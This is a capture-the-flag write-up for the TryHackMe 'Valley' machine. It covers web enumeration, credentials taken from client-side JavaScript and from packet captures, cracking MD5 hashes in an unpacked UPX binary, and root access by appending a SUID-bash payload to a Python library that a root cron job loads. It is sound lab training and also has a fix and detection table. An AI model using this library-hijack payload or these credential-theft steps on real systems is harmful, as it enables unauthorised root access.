# Valley

| | |
| --- | --- |
| **Platform** | TryHackMe |
| **Link** | <https://tryhackme.com/room/valleype> |
| **Category** | Machine |
| **Difficulty** | Easy |
| **Target OS** | Linux (Ubuntu) |
| **Completed** | 2027-01-01 |

Short version: [summary.md](summary.md)

## Overview

Valley is a photography company's web server. Notes left on the website led to a hidden login page with its password written in the JavaScript. That password was reused on an FTP server holding packet captures, and one capture contained a working SSH login.

From there, a password hidden in a custom program gave me a second user. That user's group could edit a Python library that a root job loads, which gave me root.

## Reconnaissance

I scanned all 65,535 ports first, because nmap only checks the 1,000 most common by default. I then ran a detailed scan on just the open ones.

```bash
export TARGET=TARGET_IP
nmap -p- --min-rate 1000 -oN ports.txt "$TARGET"
nmap -sV -sC -p 22,80,37370 -oN services.txt "$TARGET"
```

```text
PORT      STATE SERVICE VERSION
22/tcp    open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.5 (Ubuntu Linux; protocol 2.0)
80/tcp    open  http    Apache httpd 2.4.41 ((Ubuntu))
37370/tcp open  ftp     vsftpd 3.0.3
```

| Port | Service | Version | Notes |
| --- | --- | --- | --- |
| 22 | SSH | OpenSSH 8.2p1 | Needs credentials, so left for later |
| 80 | HTTP | Apache 2.4.41 | Best starting point |
| 37370 | FTP | vsftpd 3.0.3 | Unusual port, missed by a default scan |

## Enumeration

### HTTP on port 80

The site linked to `/gallery/gallery.html` and `/pricing/pricing.html`, with no login in sight. I searched for folders that weren't linked:

```bash
gobuster dir -u http://TARGET_IP -w /usr/share/wordlists/dirb/common.txt
```

This added `/static/` to the list. Removing the filename from the pricing URL also showed that directory listing was on, and the folder contained `note.txt`:

```text
J,
Please stop leaving notes randomly on the website
-RP
```

That suggested there were more notes to find. Gobuster only searches one level at a time, so I ran it again inside `/static/`:

```bash
gobuster dir -u http://TARGET_IP/static/ -w /usr/share/wordlists/dirb/common.txt
```

```text
00                   (Status: 200) [Size: 127]
11                   (Status: 200) [Size: 627909]
1                    (Status: 200) [Size: 2473315]
3                    (Status: 200) [Size: 421858]
...
```

Everything was a large image except `00`, at 127 bytes. It was another note:

```text
dev notes from valleyDev:
-add wedding photo examples
-redo the editing on #4
-remove /dev1243224123123
-check for SIEM alerts
```

The note gave me a possible username, `valleyDev`, and a folder that no wordlist would have guessed.

### Hidden developer login

`/dev1243224123123/` was a login page. Its `<form>` tag had no `action` or `method`, which suggested that the browser was checking the login rather than the server. The page's `dev.js` file confirmed it:

```javascript
if (username === "siemDev" && password === "california") {
    window.location.href = "/dev1243224123123/devNotes37370.txt";
```

This gave me a set of credentials. It also meant the login protected nothing, because the page behind it could be opened directly:

```text
dev notes for ftp server:
-stop reusing credentials
-check for any vulnerabilies
-stay up to date on patching
-change ftp port to normal port
```

The note mentions an FTP server and reused credentials, and the filename contains 37370, the FTP port.

### FTP on port 37370

The `siemDev` login worked on FTP:

```bash
ftp TARGET_IP 37370
```

```text
-rw-rw-r--    1 1000     1000         7272 Mar 06  2023 siemFTP.pcapng
-rw-rw-r--    1 1000     1000      1978716 Mar 06  2023 siemHTTP1.pcapng
-rw-rw-r--    1 1000     1000      1972448 Mar 06  2023 siemHTTP2.pcapng
```

I downloaded all three packet captures with `mget *`.

## Initial access

**Weakness:** credentials sent over unencrypted HTTP (CWE-319), then reused for SSH

Login forms are normally sent as POST requests, and plain HTTP can be read by anyone who captures it. I filtered both HTTP captures for POST requests:

```bash
tshark -r siemHTTP1.pcapng -Y 'http.request.method == "POST"'
tshark -r siemHTTP2.pcapng -Y 'http.request.method == "POST"'
```

The first had none. In the second, most results were certificate checks (OCSP), but packet 2335 was a form sent to `/index.html`:

```bash
tshark -r siemHTTP2.pcapng -Y 'frame.number == 2335' -O urlencoded-form
```

```text
HTML Form URL Encoded: application/x-www-form-urlencoded
    Form item: "uname" = "valleyDev"
    Form item: "psw" = "ph0t0s1234"
    Form item: "remember" = "on"
```

The same username and password worked for SSH, and the user flag was in the home folder:

```bash
ssh valleyDev@TARGET_IP
```

```text
uid=1002(valleyDev) gid=1002(valleyDev) groups=1002(valleyDev)
```

## Privilege escalation

### valleyDev to valley

**From:** `valleyDev` **To:** `valley`

**Weakness:** credentials stored in a program (CWE-798) as unsalted MD5 hashes (CWE-916)

`valleyDev` couldn't use `sudo`, but `/home` contained a program that any user could read:

```text
-rwxrwxr-x  1 valley    valley    749128 Aug 14  2022 valleyAuthenticator
```

I copied it to my machine and searched it for readable text:

```bash
scp valleyDev@TARGET_IP:/home/valleyAuthenticator .
strings valleyAuthenticator | grep -iE "user|pass|pack"
```

```text
 is your usernad
Ol: /passwXd.{
$Info: This file is packed with the UPX executable packer http://upx.sf.net $
```

The text was garbled because the program was compressed with UPX, which can also unpack it:

```bash
upx -d -o va-unpacked valleyAuthenticator
strings va-unpacked | grep -B6 -A6 "your username"
```

```text
e6722920bab2326f8217e4bf6b1b58ac
dd2921cc76ee3abfd2beb60709056cfb
Welcome to Valley Inc. Authenticator
What is your username:
What is your password:
```

Two 32-character hexadecimal strings next to a login prompt looked like MD5 hashes. I saved them to `hashes.txt` and cracked them:

```bash
john --format=raw-md5 --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt
```

```text
valley           (?)
liberty123       (?)
```

`valley` was also the owner of the program, so I used it as the username with `liberty123` as the password:

```bash
su valley
```

```text
uid=1000(valley) gid=1000(valley) groups=1000(valley),1003(valleyAdmin)
```

### valley to root

**From:** `valley` **To:** `root`

**Weakness:** a Python library loaded by a root job can be edited by a normal user's group (CWE-732)

`/etc/crontab` contained a job that runs a Python script as root every hour:

```text
1  *    * * *   root    python3 /photos/script/photosEncrypt.py
```

Only root could edit the script, but it starts with `import base64`, so root also runs whatever is in that library. I checked what the `valleyAdmin` group owned, and which file the import loads:

```bash
find / -group valleyAdmin 2>/dev/null
python3 -c "import base64; print(base64.__file__)"
```

```text
/usr/lib/python3.8
/usr/lib/python3.8/base64.py

/usr/lib/python3.8/base64.py
```

They were the same file. This technique is called Python library hijacking. I added one line to the end of it:

```bash
echo 'import os; os.getuid()==0 and os.system("cp /bin/bash /tmp/rootbash; chmod 4755 /tmp/rootbash")' >> /usr/lib/python3.8/base64.py
```

When root loads the library, this creates a copy of `bash` that is owned by root and has the SUID bit set, so it runs with root's permissions whoever starts it. The `os.getuid()==0` check means nothing happens when other users load it.

I then waited for the file to appear:

```bash
until [ -u /tmp/rootbash ]; do sleep 5; done; ls -la /tmp/rootbash
```

```text
-rwsr-xr-x 1 root root 1183448 Jan  1 02:49 /tmp/rootbash
```

Bash normally drops SUID permissions when it starts, and `-p` tells it to keep them:

```bash
/tmp/rootbash -p
cat /root/root.txt
```

On a real test, I would back up the library before changing it, then restore it and delete the SUID file afterwards.

## Flags

| Flag | Where it was found | Value |
| --- | --- | --- |
| User | `/home/valleyDev/user.txt` | `[REDACTED]` |
| Root | `/root/root.txt` | `[REDACTED]` |

## Dead ends

- **Looking for a vsftpd exploit.** The well-known Metasploit backdoor affects vsftpd 2.3.4, and this was 3.0.3. Checking the exact version ruled it out.
- **Considering subdomain enumeration.** I only had an IP address and no domain name, so searching for directories was the right approach.
- **A failed FTP login.** I typed `siemDEV` instead of `siemDev`. Linux usernames are case-sensitive, and the error doesn't say which part was wrong.
- **Searching the packed program.** `strings` was nearly useless until I spotted the UPX line and unpacked the file.

## Fixing and detecting it

| Weakness | Fix | Detection |
| --- | --- | --- |
| Notes and directory listings exposed on the website | Turn off directory listing (`Options -Indexes`) and keep notes off the web server | Many 404 errors from one address in the Apache access log, which is typical of directory scanning |
| Login checked in the browser, with the password in the JavaScript | Check logins on the server, and never put secrets in code sent to the browser | Scan code for secrets before release |
| Same credentials used on more than one service | Use unique passwords, and SSH keys instead of passwords | One address logging in to several services or accounts in a short time |
| Login sent over plain HTTP | Use HTTPS everywhere, and treat packet captures as sensitive files | Network monitoring rules for passwords sent in plain text |
| Password stored in a program as unsalted MD5 | Keep credentials out of programs, and use a slow, salted hash such as Argon2id | Scan programs for embedded secrets before release |
| Python library editable by a normal user's group | Make system libraries writable by root only, and check what root's scheduled jobs load | File integrity monitoring on `/usr/lib/python3*`, and alerts for new SUID files |

## Lessons learned

- **Scan every port.** The FTP server was on 37370, which a default nmap scan would have missed.
- **Compare sizes in long lists of results.** The note stood out because it was 127 bytes among multi-megabyte images.
- **Try every set of credentials on every service.** Password reuse was behind two of the steps here.
- **Check what a privileged script loads, not just the script.** The script was locked down, but the library it imported wasn't.
- **`/etc/crontab` may not show every scheduled job.** It pointed to 03:01, but root ran my code at 02:49, so something else had loaded the library.

## Tools and references

- nmap, gobuster, ftp, tshark, strings, UPX, John the Ripper (with the `rockyou` wordlist)
- [MITRE ATT&CK T1574: Hijack Execution Flow](https://attack.mitre.org/techniques/T1574/)
- [CWE-732: Incorrect Permission Assignment for Critical Resource](https://cwe.mitre.org/data/definitions/732.html)
